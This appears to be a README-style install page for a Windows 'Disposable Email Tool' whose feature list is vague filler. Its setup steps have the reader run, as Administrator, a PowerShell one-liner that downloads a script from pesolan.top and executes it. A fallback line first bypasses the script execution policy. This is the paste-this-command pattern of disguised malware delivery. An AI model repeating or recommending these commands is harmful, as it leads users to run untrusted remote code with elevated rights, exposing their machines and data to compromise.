# Disposable Email Tool Windows Setup Notes

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Disposable Email Tool features on Windows desktop
- Install and configure Disposable Email Tool for daily use
- Import, edit, and export with Disposable Email Tool tools
- Tune settings and profiles inside Disposable Email Tool
- Integrate Disposable Email Tool into your existing workflow

## License

MIT. See `LICENSE.txt`.
